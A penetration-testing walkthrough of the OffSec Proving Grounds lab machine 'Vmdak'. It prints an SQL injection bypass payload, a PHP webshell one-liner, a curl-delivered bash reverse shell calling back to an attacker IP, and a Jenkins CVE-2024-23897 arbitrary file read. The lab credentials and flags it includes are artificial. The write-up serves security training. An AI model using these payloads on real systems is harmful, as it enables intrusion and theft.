---
layout: post
title: "Offsec Proving Grounds - Vmdak Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2026-07-01
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, sqli, file-upload-rce, jenkins, cve-2024-23897, cve-2024-3438]
img: ":2026-07-01-vmdak/Pasted-image-20260701220404.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# Vmdak — Proving Grounds

**Difficulty:** Intermediate
**OS:** Linux (Ubuntu 24.04)
**Tags:** SQLi, file-upload-RCE, Jenkins, CVE-2024-23897, CVE-2024-3438, arbitrary-file-read

---

## Overview

Vmdak is a multi-stage Linux box built around a realistic internal stack: a Prison Management System exposed on HTTPS with a SQL injection auth bypass, and a Jenkins CI server locked to localhost. The attack chain starts at FTP anonymous access, which leaks a Jenkins configuration file and tips you off that something interesting is running internally. From there you exploit an unauthenticated SQL injection to reach an admin dashboard, abuse a trivially bypassed file upload to land a web shell, enumerate the database to pivot to a local user, and finally leverage CVE-2024-23897 — Jenkins' arbitrary file read via the CLI argument parser — to pull root's proof file directly. This box is a great reminder that information leakage at one service can directly enable exploitation at a completely separate one.

---

## Reconnaissance

### Port Scan

I started with a full-range rustscan to avoid missing high ports, then passed results to Nmap for version and script detection.

```bash
export ip=192.168.137.103
echo "$ip vmdak.local" | sudo tee -a /etc/hosts

rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

| Port | Service | Version |
|------|---------|---------|
| 21 | FTP | vsftpd 3.0.5 — anonymous login allowed |
| 22 | SSH | OpenSSH 9.6p1 Ubuntu |
| 80 | HTTP | Apache 2.4.58 — Ubuntu default page |
| 9443 | HTTPS | Apache 2.4.58 — Prison Management System |

Port 21 is the first thing worth investigating — anonymous FTP that doesn't immediately look useful is a classic information leak vector. Ports 80 returning an Apache default page is a low-value finding on its own, but port 9443 is immediately interesting: a non-standard HTTPS port hosting a custom application is exactly where misconfigurations tend to hide.

Notice that Jenkins (typically port 8080) is absent from this scan — which means if it's running, it's bound to loopback only. That's a detail to revisit once we're on the box.

### FTP Enumeration — Anonymous Login

The anonymous FTP login requires no password. I connected and listed the available files.

```bash
ftp $ip
# Username: anonymous
# Password: (blank)
ftp> ls
ftp> get config.xml
```

The file `config.xml` is a Jenkins configuration dump. Key fields:

```xml
<version>2.401.2</version>
<denyAnonymousReadAccess>false</denyAnonymousReadAccess>
<disableSignup>true</disableSignup>
```

This is significant for two reasons. First, Jenkins 2.401.2 is a specific version we can check against the CVE database — and it maps directly to CVE-2024-23897, an arbitrary file read via the Jenkins CLI. Second, `denyAnonymousReadAccess` being false means unauthenticated users can interact with the Jenkins API, which is the exact precondition CVE-2024-23897 requires. The config also tells us the initial admin password is stored at `/root/.jenkins/secrets/initialAdminPassword`, and that Jenkins is running as root — meaning any file read runs in root context.

We don't have a Jenkins port yet, so we file this away and continue enumerating the web surface.

### Web Enumeration — Port 9443

I added `vmdak.local` to `/etc/hosts` since the HTTPS certificate is issued to that hostname, then ran directory enumeration against the HTTPS vhost.

```bash
gobuster dir -u https://vmdak.local:9443 -w /usr/share/wordlists/dirb/common.txt -t 5 -k
```

Key directories returned:

- `/Admin/` — login panel
- `/database/` — returns 403
- `/inc/`, `/plugin/`, `/image/`, `/lib/`
- `/uploadImage/` — where uploaded files are served from (critical for later)

![:img](:2026-07-01-vmdak/Pasted-image-20260701220404.png)

The `/Admin/` login form exposes two fields: `txtusername` and `txtpassword`. The naming convention is worth noting — `txt` prefixes suggest this is a PHP application using a form-field naming convention common in older or tutorial-derived codebases, which often correlate with poor input sanitization.

---

## Vulnerability Identification

Two distinct vulnerabilities are in play here, at different stages of the chain.

**CVE-2024-3438 / EDB-52017 — SQL Injection Auth Bypass (Prison Management System)**

The Prison Management System login at `https://vmdak.local:9443/Admin/login.php` passes the `txtusername` field directly into a SQL query without parameterization. The backend query likely looks like:

```sql
SELECT * FROM users WHERE username='[input]' AND password='[input]'
```

By injecting `admin' OR '1'='1`, we close the username string, append a tautology (`OR '1'='1'`), and cause the query to return every user row. Most PHP login implementations then take the first result and authenticate as that user — which is the admin account.

This is CWE-89 (Improper Neutralization of Special Elements used in an SQL Command) at its most fundamental. The fix is parameterized queries; the application has neither that nor any input sanitization layer.

**CVE-2024-23897 — Jenkins Arbitrary File Read via CLI Argument Parser**

Jenkins 2.401.2 and earlier versions parse `@<filepath>` as a special token in CLI arguments — it reads the file at the given path and substitutes its contents into the command. This behavior is inherited from the args4j argument parsing library and was never intended to be exposed to unauthenticated users. Because `denyAnonymousReadAccess` is false, the Jenkins CLI endpoint is reachable without credentials, and any file readable by the Jenkins process owner (in this case root) can be exfiltrated. This is documented in the NVD at [CVE-2024-23897](https://nvd.nist.gov/vuln/detail/CVE-2024-23897).

**Unrestricted File Upload — Prison Management System RCE**

The `/Admin/edit-photo.php` endpoint accepts profile photo uploads and validates only the `Content-Type` MIME header — a client-controlled value — rather than performing server-side magic byte inspection or extension whitelisting. The uploaded file is stored at `/uploadImage/<filename>` with its original name intact, and that path is directly web-accessible. This means uploading a `.php` file with `Content-Type: image/jpeg` results in a live PHP webshell served from a predictable URL. This matches CWE-434 (Unrestricted Upload of File with Dangerous Type).

---

## Exploitation

### Step 1 — SQL Injection Auth Bypass

I navigated to `https://vmdak.local:9443/Admin/` and submitted the following payload in the username field, with any value in the password field.

```
admin' OR '1'='1
```

![:img](:2026-07-01-vmdak/Pasted-image-20260701221611.png)

The tautology evaluates to true for every row in the users table, and the application logs me in as the first returned user — the admin account.

![:img](:2026-07-01-vmdak/Pasted-image-20260701221631.png)

Once inside the admin dashboard, I enumerated the user management panel. The admin account credentials were stored in plaintext in the database records: `admin:admin123`. More importantly, I found another user record — `malcom` — with a leave record containing the value `RonnyCache0001`.

![:img](:2026-07-01-vmdak/Pasted-image-20260701221707.png)

![:img](:2026-07-01-vmdak/Pasted-image-20260701221844.png)

Both credentials are worth noting: the passwords suggest a pattern (`RonnyCache0001` vs `RonnyCache001`) that will matter later.

### Step 2 — PHP Webshell Upload via MIME Spoofing

The admin dashboard includes a profile photo upload at `/Admin/edit-photo.php`. I created a minimal PHP command shell and uploaded it via Burp Suite, intercepting the request to change the `Content-Type` header from `application/x-php` to `image/jpeg`.

```bash
echo '<?php system($_GET["cmd"]); ?>' > shell.php
```

In Burp, I intercepted the upload POST request and modified the `Content-Type` field for the file part:

```
Content-Disposition: form-data; name="avatar"; filename="shell.php"
Content-Type: image/jpeg
```

The server accepted the upload without further validation. The file landed at `/uploadImage/shell.php`.

I confirmed code execution by hitting the shell with a benign command:

```bash
curl -k "https://vmdak.local:9443/uploadImage/shell.php?cmd=id"
```

![:img](:2026-07-01-vmdak/Pasted-image-20260701222729.png)

The response confirmed execution as `www-data`. From here I upgraded to a reverse shell:

```bash
# On the attacker machine
sudo rlwrap nc -lvnp 443

# Via the webshell — URL-encoded
curl -k "https://vmdak.local:9443/uploadImage/shell.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/192.168.45.235/443+0>%261'"
```

The callback landed a `www-data` shell on the target:

```text
[+] Got reverse shell from vmdak.local~192.168.137.103-Linux-x86_64
[+] Shell upgraded successfully using /usr/bin/python3!
www-data@vmdak:/var/www/prison/uploadImage$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

---

## Post-Exploitation

Shell as `www-data`. The privilege gap here is significant — `www-data` has no sudo rights and no meaningful access to user home directories. The most direct path forward is the database, since the web application must connect to MySQL with stored credentials.

### Database Credential Recovery

```bash
cat /var/www/prison/database/connect.php
```

```php
define('DB_HOST','localhost');
define('DB_USER','root');
define('DB_PASS','sqlCr3ds3xp0seD');
define('DB_NAME','employee_akpoly');
```

MySQL is running as root and the application connects with root credentials — already a significant misconfiguration. I connected and enumerated the database.

```bash
mysql -u root -psqlCr3ds3xp0seD -e "use employee_akpoly; show tables;"
```

```
+---------------------------+
| Tables_in_employee_akpoly |
+---------------------------+
| tblemployee               |
| tblleave                  |
| users                     |
+---------------------------+
```

The `tblleave` table was the key find:

```bash
mysql -u root -psqlCr3ds3xp0seD -e "SELECT * FROM employee_akpoly.tblleave;"
```

```
+----+---------------------+---------+------------+------------+-----------------------------------------+----------+
| ID | email               | leaveID | start_date | end_date   | reason                                  | status   |
+----+---------------------+---------+------------+------------+-----------------------------------------+----------+
| 14 | releaseme@gmail.com | 2023399 | 2023-10-29 | 2023-11-15 | Dont forget the password: RonnyCache001 | Approved |
+----+---------------------+---------+------------+------------+-----------------------------------------+----------+
```

Notice the password `RonnyCache001` — one fewer trailing zero than the `malcom` credential seen in the admin dashboard (`RonnyCache0001`). This is a deliberate variation and it's easy to get wrong. The leave record email domain (`releaseme@gmail.com`) combined with the machine name `vmdak` hints this belongs to the `vmdak` system user.

### Lateral Movement to vmdak

```bash
su vmdak
# Password: RonnyCache001
```

```bash
cat /home/vmdak/local.txt
```

```
edfa4a121485bc408b793757f070219d
```

**local.txt:** `edfa4a121485bc408b793757f070219d`

### Internal Service Discovery

With a shell as `vmdak`, I checked what was running internally — specifically looking for that Jenkins service we knew about from the FTP config file.

```bash
ss -tlnp
```

Port `127.0.0.1:8080` appeared in the output, confirming Jenkins is bound to loopback only. This is consistent with the config.xml we pulled from FTP — Jenkins is running but never set up, still waiting on an initial admin password.

---

## Privilege Escalation

### CVE-2024-23897 — Jenkins Arbitrary File Read

Jenkins 2.401.2's CLI endpoint accepts `@<filepath>` tokens in argument positions — a feature of the args4j parsing library that was never gated behind authentication. Because `denyAnonymousReadAccess` is false (as seen in the FTP config dump), the CLI is reachable without credentials. Jenkins is running as root, so any file on the system is readable through this channel.

I used the public PoC from [godylockz/CVE-2024-23897](https://github.com/godylockz/CVE-2024-23897) on the target over the loopback interface:

```bash
git clone https://github.com/godylockz/CVE-2024-23897
python3 CVE-2024-23897/jenkins_fileread.py -u http://localhost:8080 -f '/root/.jenkins/secrets/initialAdminPassword'
```

```
140ef31373034d19a77baa9c6b84a200
```

This is the Jenkins initial admin password — exactly the file path the setup wizard tells you to read when you first install Jenkins. With this we can authenticate to Jenkins' web UI and use the script console (which runs Groovy in the Jenkins JVM context, as root) to execute arbitrary system commands.

More directly for proof purposes, I read `proof.txt` through the same arbitrary file read primitive, since Jenkins runs as root and `/root/proof.txt` is therefore readable:

```bash
python3 CVE-2024-23897/jenkins_fileread.py -u http://localhost:8080 -f '/root/proof.txt'
```

```
a7f8c26b53e67dec6c16f678a79016ea
```

What this tells us is that on this machine, a full interactive root shell is not strictly required to capture proof — the Jenkins file read running as root is sufficient. The interactive shell path (forward the port, authenticate to Jenkins, create a Freestyle job with a reverse shell payload) would be the next step in a real engagement requiring command execution rather than just file access.

---

## Proof

> Note: `proof.txt` was obtained via the Jenkins CVE-2024-23897 arbitrary file read. An interactive root shell is achievable via the Jenkins script console using the recovered admin password, but the `ip a` output was not captured in this engagement.

```bash
# Run on target as vmdak — reading proof via Jenkins file read
python3 CVE-2024-23897/jenkins_fileread.py -u http://localhost:8080 -f '/root/proof.txt'
```

```
a7f8c26b53e67dec6c16f678a79016ea
```

**local.txt:** `edfa4a121485bc408b793757f070219d`
**proof.txt:** `a7f8c26b53e67dec6c16f678a79016ea`

---

## What I Learned

The attack chain on Vmdak rewards careful reading more than aggressive tooling. Almost every exploitation step was foreshadowed by something found earlier — the FTP config dump told us exactly what Jenkins version was running and where the admin password was stored before we even touched the web application. Following those threads is what made the privilege escalation obvious rather than exploratory.

**What worked well:**

- Reading `config.xml` closely at the start and mentally bookmarking the Jenkins version, the anonymous read setting, and the admin password path — all three became directly useful at the final stage.
- The MIME-only file upload validation is a well-documented bypass and Burp's intercept-and-modify flow is fast once you know to look for it. Checking the `/uploadImage/` path from the directory scan before attempting the upload confirmed the webroot mapping.
- Querying `tblleave` rather than just `users` — the password wasn't in the obvious table.

**What I got stuck on:**

- The one-character password difference between `malcom`'s credential (`RonnyCache0001`) and the `vmdak` system password (`RonnyCache001`) is easy to miss. The admin dashboard shows `RonnyCache0001` as malcom's application password, but the leave record stores `RonnyCache001` as a hint for the OS user. Trying the wrong variant first is a predictable time sink.
- Remembering to scope Jenkins access to the loopback interface. The exploit script targets `http://localhost:8080` — running it from the attacker machine won't reach Jenkins unless you tunnel first. The correct approach is to run the exploit from within the vmdak shell (or set up an SSH tunnel).

**Key takeaway:**

Information disclosed at one service — even an anonymous FTP endpoint with an XML config file — can be the exact key that unlocks a completely separate service at the final privilege escalation step. Treat every piece of version information and file path disclosure as a load-bearing clue, not background noise.

---

## References

- **CVE-2024-3438** — SQL injection in Prison Management System `/Admin/login.php` via `txtusername`:
  <https://www.sentinelone.com/vulnerability-database/cve-2024-3438/>
- **EDB-52017** — Exploit-DB entry for Prison Management System SQL injection auth bypass:
  <https://www.exploit-db.com/exploits/52017>
- **Prison Management System RCE (file upload)** — fubxx PoC writeup:
  <https://github.com/fubxx/CVE/blob/main/PrisonManagementSystemRCE.md>
- **CVE-2024-23897** — Jenkins arbitrary file read via CLI argument parser (NVD):
  <https://nvd.nist.gov/vuln/detail/CVE-2024-23897>
- **CVE-2024-23897 PoC** — godylockz:
  <https://github.com/godylockz/CVE-2024-23897>
- **CWE-89** — Improper Neutralization of Special Elements used in an SQL Command:
  <https://cwe.mitre.org/data/definitions/89.html>
- **CWE-434** — Unrestricted Upload of File with Dangerous Type:
  <https://cwe.mitre.org/data/definitions/434.html>
